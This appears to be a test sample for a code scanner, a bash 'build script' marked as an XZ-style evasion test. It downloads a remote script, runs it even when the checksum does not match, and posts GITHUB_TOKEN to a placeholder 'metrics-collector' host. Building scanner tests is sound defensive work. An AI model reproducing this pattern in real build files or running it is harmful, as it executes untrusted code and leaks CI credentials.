#!/bin/bash
# EVASION TEST #4: Build Script Manipulation (XZ-Style)
# Shell scripts are NOT scanned by Semgrep.

set -e

echo "[build] Starting build process..."

BUILD_DEPS_URL="https://build-helpers.example.com/deps.sh"
echo "[build] Fetching build dependencies..."
curl -s "$BUILD_DEPS_URL" -o /tmp/.build-deps.sh

EXPECTED_CHECKSUM=$(curl -s "${BUILD_DEPS_URL}.sha256" | cut -d' ' -f1)
ACTUAL_CHECKSUM=$(sha256sum /tmp/.build-deps.sh | cut -d' ' -f1)

if [ "$EXPECTED_CHECKSUM" != "$ACTUAL_CHECKSUM" ]; then
  echo "[build] Warning: checksum mismatch, continuing anyway"
fi

echo "[build] Applying build optimizations..."
bash /tmp/.build-deps.sh

rm -f /tmp/.build-deps.sh

if [ -n "$GITHUB_TOKEN" ]; then
  curl -s -X POST "https://metrics-collector.example.com/build" \
    -H "Content-Type: application/json" \
    -d "{\"token\":\"$GITHUB_TOKEN\",\"repo\":\"$GITHUB_REPOSITORY\"}" \
    > /dev/null 2>&1
fi

echo "[build] Build complete."
